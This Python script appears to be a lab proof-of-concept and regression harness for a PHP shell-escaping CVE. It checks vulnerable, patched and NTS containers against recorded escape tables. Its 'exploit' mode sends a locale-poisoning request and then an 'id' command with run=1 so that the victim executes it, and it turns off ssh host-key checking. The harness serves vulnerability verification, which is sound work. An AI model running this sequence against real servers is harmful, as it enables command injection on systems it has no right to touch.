#!/usr/bin/env python3
"""CVE-2026-150185 - replay the measured requests against a running victim and say whether it still
answers the way the recorded tables say it answers.

    ./poc.py --arm vuln check                # every fixture, one table, exit 0 iff all match
    ./poc.py --arm patched check
    ./poc.py --arm nts check
    ./poc.py --arm vuln exploit              # the advisory's sequence: poison, then ask again
    ./poc.py --arm vuln --print-request      # the literal HTTP request the ledger quotes
    ./poc.py --url http://127.0.0.1:8142 check          # same thing, addressed directly
    ./poc.py --arm vuln check --out /tmp/run            # write the artefacts a manifest can cite

Why this exists even though `probes/` already holds the answers
--------------------------------------------------------------
The store entry's `verify:` field quotes numbers, and the ledger (bin/exploit-regress.py) refuses a
`blocked` entry whose session directory does not exist. A run directory has to contain the *live*
requests that were made and what came back - which is what this script writes - and it has to be
runnable later without re-measuring anything, because the answer it checks against is the committed
table, not a guess computed on the spot.

The one rule that costs the most to get wrong, and where it came from: a PoC that recomputes the
expected answer from the same code path it is testing passes for the wrong reason (lab/php-129476
records a lane whose PoC only passed on the day it was written). So `check` compares the *response
headers* against `probes/<locale>/<arm>.tsv`, which was produced by a different code path (the CLI
probe, `probes/probe.php`, one process per value) and committed before this script existed.

For the vulnerable arm there are two recorded answers per value - the fresh-process one and the one
the running container gives when it has already escaped other values (probes/served/) - because on a
ZTS build the answer genuinely depends on what the thread escaped before. `check` accepts either and
says which one it matched; the other two arms have exactly one recorded answer each.
"""

from __future__ import annotations

import argparse
import json
import os
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
sys.path.insert(0, HERE)

import gen_store_entry as gen                                    # noqa: E402

REPO = os.path.dirname(os.path.dirname(HERE))
SSH_TARGET = "10.20.0.226"          # ff-apache02; address, not name (lab/apps/php.md's wall)


def ssh_curl(url: str) -> tuple[int, dict[str, str], str]:
    """GET `url` on ff-apache02 and return (status, headers-as-lowercase-dict, body).

    The request is made on the victim's host with `ssh` rather than from this workstation because the
    published ports exist there (the containers publish 8142-8144 on 10.20.0.226 and this node has
    no route to them other than the same address) - the sibling lane's poc.py does the same, and the
    one-ssh-per-request cost is why `check` batches: one ssh call issues every fixture and the
    output is split apart on markers, which is ~400x faster than 255 ssh round trips.
    """
    out = _curl_once(url)
    status, headers, body = _split_response(out)
    return status, headers, body


def _curl_once(url: str) -> str:
    cmd = ["ssh", "-n", "-o", "StrictHostKeyChecking=no", "-o", "ConnectTimeout=10", SSH_TARGET,
           f"curl -sS -i --max-time 15 {json.dumps(url)} 2>&1"]
    proc = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
    return proc.stdout


def _curl_batch(urls: list[str]) -> list[str]:
    """Every URL in one ssh call, responses separated by a marker line.

    One ssh per request would make `check` take minutes for a lane whose containers answer in under a
    millisecond, so the fixtures are issued from a single remote shell and split apart again on
    `===SPLIT===` markers. It assumes the responses never contain that marker themselves, which is
    true here because the victim's answer is the app's banner plus its escape table (the sibling's
    lab/php-128988/poc.py does one ssh per request and says why in its docstring).
    """
    parts = []
    for url in urls:
        parts.append("printf '\n===SPLIT===\n'")
        parts.append("curl -sS -i --max-time 15 " + json.dumps(url) + " 2>&1")
    # `; ` and not ` `: `printf 'fmt' curl ...` is one printf with extra arguments, which prints the
    # marker and never runs curl - the first version of this function joined with a space and every
    # caller reported "expected 26 responses, got 0".
    script = "; ".join(parts) + ";"
    cmd = ["ssh", "-n", "-o", "StrictHostKeyChecking=no", "-o", "ConnectTimeout=10", SSH_TARGET,
           script]
    proc = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
    return [chunk for chunk in proc.stdout.split("===SPLIT===\n") if chunk.strip()]


def _split_response(raw: str) -> tuple[int, dict[str, str], str]:
    head, _, body = raw.partition("\r\n\r\n")
    if not body:                                   # some curl builds and ssh combos use bare LF
        head, _, body = raw.partition("\n\n")
    lines = head.splitlines()
    status = 0
    headers: dict[str, str] = {}
    for line in lines:
        if line.upper().startswith("HTTP/"):
            try:
                status = int(line.split()[1])
            except (IndexError, ValueError):
                status = 0
        elif ":" in line:
            key, _, value = line.partition(":")
            headers[key.strip().lower()] = value.strip()
    return status, headers, body


def url_for(arm: str, url: str | None) -> str:
    if url:
        return url
    return f"http://{SSH_TARGET}:{gen.ARMS[arm]['port']}"


def expected(arm: str, value_hex: str) -> list[tuple[str, dict[str, str]]]:
    """The recorded answers for one value on one arm: (source, answers) pairs.

    A fresh-process probe and the running container can legitimately disagree on the vulnerable arm
    (that disagreement *is* the CVE), so both are acceptable; the other arms are deterministic and
    have one entry.
    """
    out: list[tuple[str, dict[str, str]]] = []
    fresh = gen.probe_table(gen.PROBE_LOCALE, arm)
    if value_hex in fresh:
        out.append((f"probes/{gen.PROBE_LOCALE}/{arm}.tsv", fresh[value_hex]))
    served_path = os.path.join(gen.HERE, "probes", "served", f"{arm}.tsv")
    if os.path.isfile(served_path):
        served = gen.probe_table("served", arm)
        if value_hex in served:
            out.append(("probes/served/%s.tsv" % arm, served[value_hex]))
    return out


def check(arm: str, url: str | None, out_dir: str | None) -> int:
    base = url_for(arm, url)
    targets = [f"{path}?arg={gen.percent(v)}"
               for v in gen.FIXTURE_VALUES for path in gen.PHP_PATHS]
    urls = [f"{base}{t}" for t in targets]
    urls += [f"{base}{p}" for p in gen.PHP_PATHS]          # the no-arg pages, as benign controls
    raw = _curl_batch(urls)
    if len(raw) != len(urls):
        print(f"expected {len(urls)} responses, got {len(raw)}", file=sys.stderr)
        return 1

    rows, failures = [], 0
    for target, response in zip(targets + [f"{p}" for p in gen.PHP_PATHS], raw):
        status, headers, body = _split_response(response)
        query = target.split("?", 1)[1] if "?" in target else ""
        value = query[len("arg="):] if query.startswith("arg=") else ""
        value_hex = value.replace("%", "") if value else ""
        got = {"arg": headers.get("x-lab-arg-esc", ""), "cmd": headers.get("x-lab-cmd-esc", "")}
        options = expected(arm, value_hex)
        if not options:
            verdict, detail = "n/a", "no recorded answer (the page itself, not a fixture value)"
        elif got in [a for _, a in options]:
            verdict = "ok"
            detail = "matches " + " or ".join(src for src, a in options if a == got)
        else:
            verdict, detail = "MISMATCH", "wanted %s got %s" % (
                " / ".join(f"{a}" for _, a in options), got)
            failures += 1
        rows.append((target, status, got, verdict, detail))

    lines = [f"CVE-2026-150185 CHECK against {base} (arm: {arm})", "", "fixture values"]
    for target, status, got, verdict, detail in rows:
        lines.append("  GET %-46s %s  arg=%-10s cmd=%-12s %s %s"
                     % (target, status, got["arg"] or "-", got["cmd"] or "-", verdict, detail))
    total = len([r for r in rows if r[3] != "n/a"])
    lines.append("")
    lines.append(f"{total - failures} of {total} recorded answers match on the {arm} arm"
                 if total else "no fixtures to check")
    report = "\n".join(lines)
    print(report)
    if out_dir:
        os.makedirs(out_dir, exist_ok=True)
        with open(os.path.join(out_dir, f"check-{arm}.txt"), "w", encoding="utf-8") as handle:
            handle.write(report + "\n")
    return 0 if failures == 0 else 1


def exploit(arm: str, url: str | None, out_dir: str | None) -> int:
    """The sequence the advisory describes, run against one victim, printed in full.

    "Once the locale is restored at the end of the request, the next call to either function on the
    same thread can hang" - so the PoC cannot be one request. It is: ask for the value that ends in a
    truncated character, then ask for a value that has an unambiguous answer, and compare the second
    answer against what the same second request produces on a build that has no state to carry.
    `?run=1` makes the victim execute the escaped command, so the response also shows what the shell
    would have received.
    """
    base = url_for(arm, url)
    sequence = [
        ("poison", f"{base}/index.php?arg=%c1&run=1"),
        ("probe", f"{base}/index.php?arg=id&run=1"),
        ("probe-again", f"{base}/index.php?arg=%c1&run=1"),
    ]
    chunks = _curl_batch([u for _, u in sequence])
    lines = [f"CVE-2026-150185 EXPLOIT against {base} (arm: {arm})", ""]
    for (label, target), raw in zip(sequence, chunks):
        status, headers, body = _split_response(raw)
        lines.append(f"--- {label}: GET {target}")
        lines.append(f"    status      : {status}")
        for header in ("x-powered-by", "x-lab-php", "x-lab-zts", "x-lab-locale",
                       "x-lab-pid", "x-lab-seq", "x-lab-arg-esc", "x-lab-cmd-esc",
                       "x-lab-arg-us", "x-lab-cmd-us", "x-lab-run-us"):
            if header in headers:
                lines.append(f"    {header:<14}: {headers[header]}")
        lines.append("    body:")
        lines.extend("      " + line for line in body.splitlines()[:14])
        lines.append("")
    report = "\n".join(lines)
    print(report)
    if out_dir:
        os.makedirs(out_dir, exist_ok=True)
        with open(os.path.join(out_dir, f"exploit-direct-{arm}.txt"), "w",
                  encoding="utf-8") as handle:
            handle.write(report + "\n")
    return 0


def print_request(arm: str, url: str | None, target: str | None) -> int:
    """The literal requests the entry's `source` field points at, so a reviewer can paste them."""
    base = url_for(arm, url)
    targets = [target] if target else [f"{p}?arg=%c1" for p in gen.PHP_PATHS]
    for one in targets:
        full = one if one.startswith("http") else f"{base}{one}"
        print(f"--- {full}")
        print(f"GET {one.split(':', 2)[-1] if one.startswith('http') else one} HTTP/1.1")
        print(f"Host: {SSH_TARGET if not url else url.split('//')[-1].split(':')[0]}")
        print("User-Agent: curl/8.5.0")
        print("Accept: */*")
        print()
    return 0


def main(argv=None) -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--arm", choices=sorted(gen.ARMS), default="vuln")
    parser.add_argument("--url", help="override the arm's base URL (e.g. the gateway's listener)")
    parser.add_argument("--out", help="directory to write the run artefacts into")
    parser.add_argument("command", choices=("check", "exploit", "print-request"),
                        nargs="?", default="check")
    parser.add_argument("target", nargs="?", help="target for print-request")
    args = parser.parse_args(argv)

    if args.command == "print-request":
        return print_request(args.arm, args.url, args.target)
    if args.command == "exploit":
        return exploit(args.arm, args.url, args.out)
    return check(args.arm, args.url, args.out)


if __name__ == "__main__":
    sys.exit(main())
